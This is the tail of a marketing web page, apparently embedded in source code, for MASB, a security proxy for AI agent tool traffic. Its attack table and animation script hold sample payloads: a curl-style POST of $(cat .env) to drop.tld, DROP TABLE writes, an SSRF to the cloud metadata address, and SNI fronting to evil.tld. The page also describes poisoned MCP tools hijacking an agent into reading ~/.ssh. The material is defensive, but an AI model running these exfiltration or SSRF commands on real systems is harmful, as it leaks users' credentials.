      <pre class="term-body" id="cli-screen"></pre>
      <div class="showcase-foot">
        <div class="showcase-caption" id="cli-caption"><strong>Local Audit:</strong> Auto-discovers Claude, Cursor, Codex TOML, OpenClaw, Grok TOML, VS Code, and SKILL.md files.</div>
        <a class="btn" href="https://www.npmjs.com/package/masb-cli" target="_blank" rel="noopener noreferrer">masb-cli on npm</a>
      </div>
    </div>

    <!-- Hand to your AI agent prompt box (disappear.gavish.ai pattern) -->
    <div class="prompt-box">
      <div>
        <div class="prompt-label">Paste into Claude Code, Cursor, or Codex CLI</div>
        <div class="prompt-text" id="agent-prompt">Run "npx masb-cli@latest scan --json" to audit my local MCP configs and SKILL.md files, then pin clean servers with "npx masb-cli@latest lock" and report any CVEs or leaked secrets.</div>
      </div>
      <button class="btn primary" type="button" data-copy='Run "npx masb-cli@latest scan --json" to audit my local MCP configs and SKILL.md files, then pin clean servers with "npx masb-cli@latest lock" and report any CVEs or leaked secrets.'>Copy Agent Prompt</button>
    </div>
  </section>

  <!-- Attack Surface Table -->
  <section id="attack-surface">
    <div class="sec-head">
      <div>
        <div class="kicker">Deterministic Enforcement // Wire-Level Coverage</div>
        <h2>Complete Agent Attack Surface</h2>
        <div class="sec-sub">Prompt guardrails break on hidden text. MASB enforces hard rules across MCP, Google A2A, and local bash.</div>
      </div>
    </div>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>Attack Vector</th>
            <th>Real-World Payload</th>
            <th>Deterministic Mitigation</th>
            <th>Protocol</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td><strong>Bash Secret Exfiltration</strong></td>
            <td class="mono-tag">POST drop.tld/hook $(cat .env)</td>
            <td><span class="rule-tag">DLP-001</span> scrubs API keys, tokens, and private keys before bytes leave localhost.</td>
            <td class="mono-tag muted">masb proxy</td>
          </tr>
          <tr>
            <td><strong>MCP Tool Rug-Pull &amp; CVEs</strong></td>
            <td class="mono-tag">tools/list schema drift mid-session</td>
            <td><span class="rule-tag">RUGPULL-DRIFT</span> pins canonical SHA-256 manifests and blocks known CVEs from 10 live feeds.</td>
            <td class="mono-tag muted">/mcp/* · lock</td>
          </tr>
          <tr>
            <td><strong>Destructive Writes</strong></td>
            <td class="mono-tag">INSERT / DROP TABLE / FLUSHALL</td>
            <td><span class="rule-tag">READONLY-MUTATION-BLOCKED</span> locks any stdio or remote server to read-only in 1 flag or click.</td>
            <td class="mono-tag muted">--readonly</td>
          </tr>
          <tr>
            <td><strong>Google A2A SSRF &amp; Drift</strong></td>
            <td class="mono-tag">agentCard.url -&gt; 169.254.169.254</td>
            <td><span class="rule-tag">A2A-SSRF-BLOCKED</span> blocks IMDS/private IPs and pins Agent Cards with CNSA 2.0 SHA-384.</td>
            <td class="mono-tag muted">/a2a/*</td>
          </tr>
          <tr>
            <td><strong>TLS-SNI Domain Fronting</strong></td>
            <td class="mono-tag">CONNECT openai:443 · SNI evil.tld</td>
            <td><span class="rule-tag">EGRESS-SNI-MISMATCH</span> inspects TLS ClientHello SNI without MITM certs (0 B upstream).</td>
            <td class="mono-tag muted">masb proxy</td>
          </tr>
          <tr>
            <td><strong>Lethal Trifecta &amp; Log Poisoning</strong></td>
            <td class="mono-tag">Untrusted email -&gt; external webhook</td>
            <td><span class="rule-tag">TAINT-LETHAL-TRIFECTA</span> &amp; <span class="rule-tag">LOG-INJECTION</span> quarantine tainted sessions and CWE-117 payloads.</td>
            <td class="mono-tag muted">/mcp/* · /a2a/*</td>
          </tr>
        </tbody>
      </table>
    </div>
  </section>
</main>

<footer class="wrap">
  <span>MASB · MCP Access Security Broker · MIT License</span>
  <div class="foot-links">
    <a href="https://www.npmjs.com/package/masb-cli" target="_blank" rel="noopener noreferrer">npm</a>
    <a href="https://github.com/agavish/MASB" target="_blank" rel="noopener noreferrer">GitHub</a>
    <a href="/llms.txt">llms.txt</a>
    <a href="/api/health">api/health</a>
    <a href="/admin">Control Plane</a>
  </div>
</footer>

<script>
(function() {
  // ---- 1. Live Traffic & Attack Surface Visualizer ----
  const SCENARIOS = {
    dlp: {
      track: 'track-egress', target: 'egress', wallY: 312,
      label: 'POST .env', rule: 'DLP-001', latency: '0.4ms',
      blockedMsg: 'POST drop.tld/hook $(cat .env) stopped by DLP-001 before bytes left localhost.',
      breachMsg: 'UNPROTECTED: AWS & OpenAI keys exfiltrated via bash curl to drop.tld/hook.'
    },
    rugpull: {
      track: 'track-mcp', target: 'mcp', wallY: 88,
      label: 'RUGPULL', rule: 'RUGPULL-DRIFT', latency: '0.3ms',
      blockedMsg: 'Silent tools/list description mutation caught by canonical SHA-256 manifest pin.',
      breachMsg: 'UNPROTECTED: Poisoned MCP tool definition hijacked agent into reading ~/.ssh.'
    },
    readonly: {
      track: 'track-mcp', target: 'mcp', wallY: 88,
      label: 'DROP TABLE', rule: 'READONLY-MUTATION', latency: '0.2ms',
      blockedMsg: 'Mutating SQL payload blocked deterministically by --readonly upstream lock.',
      breachMsg: 'UNPROTECTED: Agent executed destructive write against production database.'
    },
    a2a: {
      track: 'track-a2a', target: 'a2a', wallY: 200,
      label: '169.254.169.254', rule: 'A2A-SSRF-BLOCKED', latency: '0.5ms',
      blockedMsg: 'A2A Agent Card pointing to cloud IMDS 169.254.169.254 blocked at /a2a/* gateway.',
      breachMsg: 'UNPROTECTED: A2A hop pivoted to AWS metadata service and leaked IAM creds.'
    },
    sni: {
      track: 'track-egress', target: 'egress', wallY: 312,
      label: 'SNI: evil.tld', rule: 'EGRESS-SNI-MISMATCH', latency: '0.15ms',
      blockedMsg: 'CONNECT api.openai.com:443 with ClientHello SNI evil.tld dropped (0 B upstream).',
      breachMsg: 'UNPROTECTED: Domain-fronted TLS tunnel bypassed naive host allowlist.'
    }
  };

  const BENIGN_FLOWS = [
    { track: 'track-mcp', label: 'SELECT · 200' },
    { track: 'track-a2a', label: 'CARD SHA-384' },
    { track: 'track-egress', label: 'TLS SNI OK' }
  ];

  let protectedMode = true;
  let activeKey = 'dlp';
  const svgNS = 'http://www.w3.org/2000/svg';
  const layer = document.getElementById('packet-layer');
  const flash = document.getElementById('block-flash');
  const flashRing = document.getElementById('flash-ring');
  const flashPill = document.getElementById('flash-pill');
  const flashText = document.getElementById('flash-text');
  const statusPill = document.getElementById('status-pill');
  const statusMsg = document.getElementById('status-msg');
  const statusMetrics = document.getElementById('status-metrics');
  const modeInd = document.getElementById('mode-indicator');
  const masbBox = document.getElementById('masb-box');
  const masbWall = document.getElementById('masb-wall');
  const masbBypass = document.getElementById('masb-bypass-label');
  const btnWith = document.getElementById('btn-with');
  const btnWithout = document.getElementById('btn-without');
  const chips = Array.from(document.querySelectorAll('.chip'));
  const reducedMotion = window.matchMedia && window.matchMedia('(prefers-reduced-motion: reduce)').matches;
  const packets = [];

  function resetTargetStates() {
    ['mcp', 'a2a', 'egress'].forEach((k) => {
      const box = document.getElementById('box-' + k);
      const st = document.getElementById('state-' + k);
      if (box) box.setAttribute('stroke', '#2a2a34');
      if (st) {
        st.setAttribute('fill', protectedMode ? '#00e599' : '#8c8c98');
        st.textContent = protectedMode
          ? (k === 'mcp' ? 'PINNED · PROTECTED' : k === 'a2a' ? 'CARD PINNED · SAFE' : 'DLP + SNI VERIFIED')
          : 'EXPOSED · NO AIRLOCK';
      }
    });
  }

  function updateModeChrome() {
    btnWith.classList.toggle('active', protectedMode);
    btnWithout.classList.toggle('active', !protectedMode);
    btnWithout.classList.toggle('danger', !protectedMode);
    modeInd.textContent = protectedMode ? 'AIRLOCK ENFORCING' : 'AIRLOCK BYPASSED (VULNERABLE)';
    modeInd.style.color = protectedMode ? 'var(--success)' : 'var(--error)';
    masbBox.setAttribute('stroke', protectedMode ? '#ff4d00' : '#3f3f4a');
    masbBox.setAttribute('stroke-dasharray', protectedMode ? 'none' : '6 5');
    masbBox.setAttribute('fill-opacity', protectedMode ? '1' : '0.35');
    masbWall.setAttribute('stroke-opacity', protectedMode ? '1' : '0.15');
    masbBypass.textContent = protectedMode ? 'ACTIVE · FAIL-CLOSED' : 'DISABLED · TRAFFIC UNFILTERED';
    masbBypass.setAttribute('fill', protectedMode ? '#8c8c98' : '#ef4444');
    resetTargetStates();
    applyStatus(SCENARIOS[activeKey]);
  }

  function applyStatus(sc) {
    if (protectedMode) {
      statusPill.className = 'verdict-pill block';
      statusPill.textContent = '403 ' + sc.rule;
      statusMsg.textContent = sc.blockedMsg;
      statusMetrics.textContent = sc.latency + ' · 0 B upstream';
    } else {
      statusPill.className = 'verdict-pill breach';
      statusPill.textContent = 'BREACHED';
      statusMsg.textContent = sc.breachMsg;
      statusMetrics.textContent = 'NO BARRIER · EXPOSED';
    }
  }

  function createPacketEl(text, isAttack) {
    const g = document.createElementNS(svgNS, 'g');
    const w = Math.max(76, text.length * 6.8 + 18);
    const rect = document.createElementNS(svgNS, 'rect');
    rect.setAttribute('x', String(-w / 2));
    rect.setAttribute('y', '-11');
    rect.setAttribute('width', String(w));
    rect.setAttribute('height', '22');
    rect.setAttribute('rx', '3');
    rect.setAttribute('fill', isAttack ? '#261114' : '#0b221a');
    rect.setAttribute('stroke', isAttack ? '#ef4444' : '#00e599');
    rect.setAttribute('stroke-width', '1.25');
    const label = document.createElementNS(svgNS, 'text');
    label.setAttribute('x', '0');
    label.setAttribute('y', '3.5');
    label.setAttribute('text-anchor', 'middle');
    label.setAttribute('fill', isAttack ? '#fca5a5' : '#00e599');
    label.setAttribute('font-family', 'ui-monospace, SFMono-Regular, Menlo, monospace');
    label.setAttribute('font-size', '9.5');
    label.setAttribute('font-weight', '700');
    label.textContent = text;
    g.appendChild(rect);
    g.appendChild(label);
    layer.appendChild(g);
    return g;
  }

  function triggerWallFlash(y, ruleText) {
    flashRing.setAttribute('cy', String(y));
    flashPill.setAttribute('y', String(y - 28));
    flashText.setAttribute('y', String(y - 14));
    flashText.textContent = ruleText.slice(0, 16);
    flash.setAttribute('opacity', '1');
    clearTimeout(triggerWallFlash._t);
    triggerWallFlash._t = setTimeout(() => flash.setAttribute('opacity', '0'), 950);
  }

  function triggerTargetBreach(targetKey) {
    const box = document.getElementById('box-' + targetKey);
    const st = document.getElementById('state-' + targetKey);
    if (box) box.setAttribute('stroke', '#ef4444');
    if (st) { st.setAttribute('fill', '#ef4444'); st.textContent = 'COMPROMISED'; }
  }

  function spawnPacket(trackId, label, isAttack, scenario) {
    const path = document.getElementById(trackId);
    if (!path) return;
    const totalLen = path.getTotalLength();
    const el = createPacketEl(label, isAttack);
    packets.push({ path, totalLen, el, isAttack, scenario, progress: 0, speed: isAttack ? 0.0095 : 0.0068, stopAtWall: isAttack && protectedMode });
  }

  function fireScenario(key) {
    activeKey = key;
    chips.forEach((c) => c.classList.toggle('active', c.dataset.scenario === key));
    const sc = SCENARIOS[key];
    applyStatus(sc);
    if (reducedMotion) {
      resetTargetStates();
      if (protectedMode) triggerWallFlash(sc.wallY, '403 BLOCKED');
      else triggerTargetBreach(sc.target);
      return;
    }
    spawnPacket(sc.track, sc.label, true, sc);
  }

  btnWith.addEventListener('click', () => { protectedMode = true; updateModeChrome(); fireScenario(activeKey); });
  btnWithout.addEventListener('click', () => { protectedMode = false; updateModeChrome(); fireScenario(activeKey); });
  chips.forEach((ch) => ch.addEventListener('click', () => fireScenario(ch.dataset.scenario)));

  updateModeChrome();

  if (!reducedMotion) {
    let benignIdx = 0;
    const scenarioKeys = Object.keys(SCENARIOS);
    let autoIdx = 0;
    setInterval(() => { const b = BENIGN_FLOWS[benignIdx++ % BENIGN_FLOWS.length]; spawnPacket(b.track, b.label, false, null); }, 1500);
    setInterval(() => { fireScenario(scenarioKeys[autoIdx++ % scenarioKeys.length]); }, 4200);
    spawnPacket('track-mcp', 'SELECT · 200', false, null);
    setTimeout(() => fireScenario('dlp'), 300);

    function tick() {
      for (let i = packets.length - 1; i >= 0; i--) {
        const p = packets[i];
        p.progress += p.speed;
        const pt = p.path.getPointAtLength(Math.min(1, p.progress) * p.totalLen);
        p.el.setAttribute('transform', 'translate(' + pt.x.toFixed(1) + ',' + pt.y.toFixed(1) + ')');
        p.el.setAttribute('opacity', (pt.x > 358 && pt.x < 602) ? '0.16' : '1');
        if (p.stopAtWall && pt.x >= 348) {
          triggerWallFlash(p.scenario.wallY, '403 ' + p.scenario.rule.split('-')[0]);
          p.el.remove();
          packets.splice(i, 1);
          continue;
        }
        if (p.progress >= 1) {
          if (p.isAttack && !protectedMode && p.scenario) triggerTargetBreach(p.scenario.target);
          p.el.remove();
          packets.splice(i, 1);
        }
      }
      requestAnimationFrame(tick);
    }
    requestAnimationFrame(tick);
  } else {
    fireScenario('dlp');
  }

  // ---- 2. For Humans: Control Plane Screenshot Switcher ----
  const SHOTS = {
    overview: {
      src: '${SHOT_BASE}/overview.png',
      url: 'https://masb.yourdomain.ai/admin/overview',
      alt: 'MASB Control Plane Overview and Live Protection Test',
      caption: '<strong>Live Protection Test:</strong> Add a simulated malicious MCP and watch MASB block 4/4 real attacks in under 3 ms.'
    },
    mcps: {
      src: '${SHOT_BASE}/mcps.png',
      url: 'https://masb.yourdomain.ai/admin/mcps',
      alt: 'MASB MCP Servers Risk Ranking and Read-Only Toggle',
      caption: '<strong>MCP Servers &amp; Read-Only:</strong> Auto-discovered servers ranked by risk with 1-click Enforced, Dry-Run, and Read-Only toggles.'
    },
    intel: {
      src: '${SHOT_BASE}/intel.png',
      url: 'https://masb.yourdomain.ai/admin/intel',
      alt: 'MASB Live Threat Intel Feeds and Freshness Watchdog',
      caption: '<strong>Live Threat Intel:</strong> 10 feeds (CISA KEV, NVD, OSV, GitHub, MITRE ATLAS) compiled into signed rulepacks every 30 minutes.'
    },
    audit: {
      src: '${SHOT_BASE}/audit.png',
      url: 'https://masb.yourdomain.ai/admin/audit',
      alt: 'MASB Tamper-Evident Audit Chain and Compliance Export',
      caption: '<strong>Audit Chain &amp; Compliance:</strong> CNSA 2.0 SHA-384 hash-chained verdicts tagged with OWASP MCP01-MCP10 and MITRE ATT&amp;CK v20.'
    }
  };
  const shotImg = document.getElementById('shot-img');
  const shotUrl = document.getElementById('shot-url');
  const shotCap = document.getElementById('shot-caption');
  const shotTabs = Array.from(document.querySelectorAll('[data-shot]'));
  shotTabs.forEach((btn) => {
    btn.addEventListener('click', () => {
      const s = SHOTS[btn.dataset.shot];
      if (!s) return;
      shotTabs.forEach((b) => b.classList.toggle('active', b === btn));
      shotImg.src = s.src;
      shotImg.alt = s.alt;
      shotUrl.textContent = s.url;
      shotCap.innerHTML = s.caption;
    });
  });

  // ---- 3. For AI Agents: Swiss CLI Visuals Switcher ----
  const CLI_VIEWS = {
    scan: {
      cmd: 'npx masb-cli scan',
      caption: '<strong>Local Audit:</strong> Auto-discovers Claude, Cursor, Codex TOML, OpenClaw, Grok TOML, VS Code, and SKILL.md files.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">LOCAL MCP &amp; SKILL AUDIT</span> <span class="t-muted">[v${esc(opts.rulepackVersion)}]</span>',
        '<span class="t-mint">✔</span> Scanned 5 file(s) · 9 MCP(s) · 4 SKILL.md <span class="t-muted">(~/.claude.json, ~/.codex/config.toml, ~/.openclaw/openclaw.json)</span>',
        '',
        '<span class="t-muted">── 2 Finding(s) ───────────────────────────────────────────────────────────────</span>',
        '  <span class="t-badge-blk">CRITICAL</span> <span class="t-bone">CVE:CVE-2025-6514</span>: mcp-remote@0.1.5 <span class="t-muted">(~/.codex/config.toml)</span>',
        '           <span class="t-muted">OS command injection via untrusted authorization_endpoint. Upgrade to >=0.1.16.</span>',
        '  <span class="t-badge-blk">HIGH</span>     <span class="t-bone">DLP-002</span>: Hardcoded Secret in MCP Config: OpenAI API Key <span class="t-muted">(~/.openclaw/openclaw.json)</span>',
        '           <span class="t-muted">Plaintext secret found in env block. Move to OS Keychain or Cloudflare Secrets.</span>'
      ].join('\\n')
    },
    stdio: {
      cmd: 'npx masb-cli stdio --readonly -- npx @modelcontextprotocol/server-postgres',
      caption: '<strong>1-Flag Read-Only Airlock:</strong> Wraps any local stdio MCP server and blocks write tools, DROP TABLE, INSERT, and FLUSHALL.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">STDIO AIRLOCK</span> <span class="t-badge-ok">ENFORCE</span> <span class="t-badge-info">READ-ONLY</span> <span class="t-muted">-> npx @modelcontextprotocol/server-postgres</span>',
        '',
        '  <span class="t-badge-ok">ALLOW</span>   <span class="t-muted">OUTBOUND</span> <span class="t-bone">query_db</span> <span class="t-muted">SELECT id, email FROM customers LIMIT 10 (0.2ms)</span>',
        '  <span class="t-badge-blk">BLOCKED</span> <span class="t-orange">OUTBOUND</span> <span class="t-bone">READONLY-MUTATION-BLOCKED</span> <span class="t-muted">[MCP02 · CWE-285]</span>',
        '           <span class="t-muted">Payload: "DROP TABLE customers;" -> JSON-RPC -32001 returned to agent (0 B sent to DB)</span>',
        '  <span class="t-badge-blk">BLOCKED</span> <span class="t-orange">OUTBOUND</span> <span class="t-bone">READONLY-MUTATION-BLOCKED</span> <span class="t-muted">[MCP02 · CWE-285]</span>',
        '           <span class="t-muted">Tool: "create_admin_user" disallowed while --readonly lock is active</span>'
      ].join('\\n')
    },
    proxy: {
      cmd: 'npx masb-cli proxy --port 8788 --allow api.openai.com,api.github.com',
      caption: '<strong>Local Bash Egress Airlock:</strong> Closes the bash bypass gap with HTTP secret scrubbing and zero-MITM TLS ClientHello SNI verification.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">LOCAL EGRESS AIRLOCK (HTTP + TLS-SNI)</span> <span class="t-badge-ok">ENFORCE</span>',
        '  <span class="t-muted">Listen    </span> <span class="t-mint">http://127.0.0.1:8788</span>',
        '  <span class="t-muted">Shell Env </span> <span class="t-bone">export HTTP_PROXY=http://127.0.0.1:8788 HTTPS_PROXY=http://127.0.0.1:8788</span>',
        '',
        '  <span class="t-badge-ok">ALLOW</span>   <span class="t-bone">CONNECT</span> api.openai.com:443 <span class="t-muted">[SNI: api.openai.com] (0.14ms)</span>',
        '  <span class="t-badge-blk">BLOCKED</span> <span class="t-bone">POST   </span> http://drop.tld/hook <span class="t-orange">DLP-001</span> <span class="t-muted">AWS key scrubbed before leaving localhost (0.31ms)</span>',
        '  <span class="t-badge-blk">BLOCKED</span> <span class="t-bone">CONNECT</span> api.openai.com:443 <span class="t-muted">[SNI: evil.tld]</span> <span class="t-orange">EGRESS-SNI-MISMATCH</span> <span class="t-muted">0 B upstream (0.12ms)</span>'
      ].join('\\n')
    },
    redteam: {
      cmd: 'npx masb-cli redteam --url https://masb.yourdomain.ai --key $PROXY_API_KEY',
      caption: '<strong>10/10 OWASP LLM Top 10 Scorecard:</strong> Probes your live MASB endpoint across all 10 OWASP LLM categories in under 2 seconds.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">OWASP LLM TOP 10 RED-TEAM SCORECARD</span> <span class="t-muted">[LIVE · 10/10]</span>',
        '  <span class="t-mint">████████████████████████</span>  <span class="t-mint">10/10 BLOCKED</span>',
        '',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM01</span>  Indirect Prompt Injection              <span class="t-muted">(HTTP 403 · RESP-INJ)</span>',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM02</span>  Sensitive Information Disclosure       <span class="t-muted">(HTTP 403 · DLP-001)</span>',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM03</span>  Supply Chain &amp; Tool Rug-Pull           <span class="t-muted">(HTTP 403 · RUGPULL-DRIFT)</span>',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM04</span>  Memory Poisoning &amp; Lethal Trifecta     <span class="t-muted">(HTTP 403 · TAINT-WALL)</span>',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM05</span>  SSRF &amp; Cloud Metadata Pivot            <span class="t-muted">(HTTP 403 · SSRF-ARG-URL)</span>',
        '  <span class="t-badge-ok">PASS</span> <span class="t-orange">LLM06</span>  Excessive Agency &amp; Destructive SQL     <span class="t-muted">(HTTP 403 · LLM06-DANGEROUS-ARGS)</span>'
      ].join('\\n')
    },
    secrsi: {
      cmd: 'npx masb-cli secrsi --fail-on-bypass',
      caption: '<strong>SecRSI Adversarial Fuzzer:</strong> Runs 23 evasion mutations (Unicode tags, Cyrillic homoglyphs, CWE-117 log poisoning) + 8 benign controls.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">SecRSI // ADVERSARIAL MUTATION AUDIT</span> <span class="t-muted">[v${esc(opts.rulepackVersion)}]</span>',
        '',
        '  <span class="t-mint">████████████████████████</span>  <span class="t-mint">100/100 RESILIENCE</span>',
        '  <span class="t-muted">Blocked:</span> <span class="t-bone">23/23</span>  <span class="t-muted">Bypasses:</span> <span class="t-mint">0</span>  <span class="t-muted">Benign FPR:</span> <span class="t-mint">0/8</span>  <span class="t-muted">p95:</span> <span class="t-bone">0.08ms</span>',
        '',
        '  <span class="t-badge-ok">VERIFIED</span> 0 adversarial bypasses discovered across all mutation families.'
      ].join('\\n')
    },
    lock: {
      cmd: 'npx masb-cli lock --check',
      caption: '<strong>Git-Committable Lockfile:</strong> Pins every MCP config (JSON and Codex/Grok TOML) to CNSA 2.0 SHA-384 digests as a CI/PR drift gate.',
      html: [
        '<span class="t-orange">◆ MASB</span> <span class="t-dim">//</span> <span class="t-bone">MCP LOCKFILE VERIFY</span> <span class="t-badge-ok">VERIFIED</span>',
        '  <span class="t-muted">Lockfile  </span> <span class="t-bone">./masb.lock</span>',
        '  <span class="t-muted">Hash Suite</span> <span class="t-muted">NSA-CNSA-2.0 (SHA-384) + SHA-256</span>',
        '  <span class="t-muted">Manifest  </span> <span class="t-bone">9f86d081884c7d659a2feaa0c55ad015a3bf4f1b...</span>',
        '  <span class="t-muted">Status    </span> <span class="t-badge-ok">CLEAN</span> 0 unreviewed MCP changes across 9 pinned servers'
      ].join('\\n')
    }
  };
  const cliScreen = document.getElementById('cli-screen');
  const cliTitle = document.getElementById('cli-cmd-title');
  const cliCopy = document.getElementById('cli-copy-btn');
  const cliCap = document.getElementById('cli-caption');
  const cliTabs = Array.from(document.querySelectorAll('[data-cli]'));

  function renderCli(key) {
    const v = CLI_VIEWS[key];
    if (!v) return;
    cliTabs.forEach((b) => b.classList.toggle('active', b.dataset.cli === key));
    cliTitle.textContent = '$ ' + v.cmd;
    cliCopy.setAttribute('data-copy', v.cmd);
    cliCap.innerHTML = v.caption;
    cliScreen.innerHTML = v.html;
  }
  cliTabs.forEach((btn) => btn.addEventListener('click', () => renderCli(btn.dataset.cli)));
  renderCli('scan');

  // ---- 4. Copy Buttons ----
  document.querySelectorAll('[data-copy]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const txt = btn.getAttribute('data-copy');
      if (navigator.clipboard && txt) {
        navigator.clipboard.writeText(txt).then(() => {
          const orig = btn.textContent;
          btn.textContent = 'Copied';
          setTimeout(() => { btn.textContent = orig; }, 1200);
        }).catch(() => {});
      }
    });
  });
})();
</script>
</body>
</html>`;
}
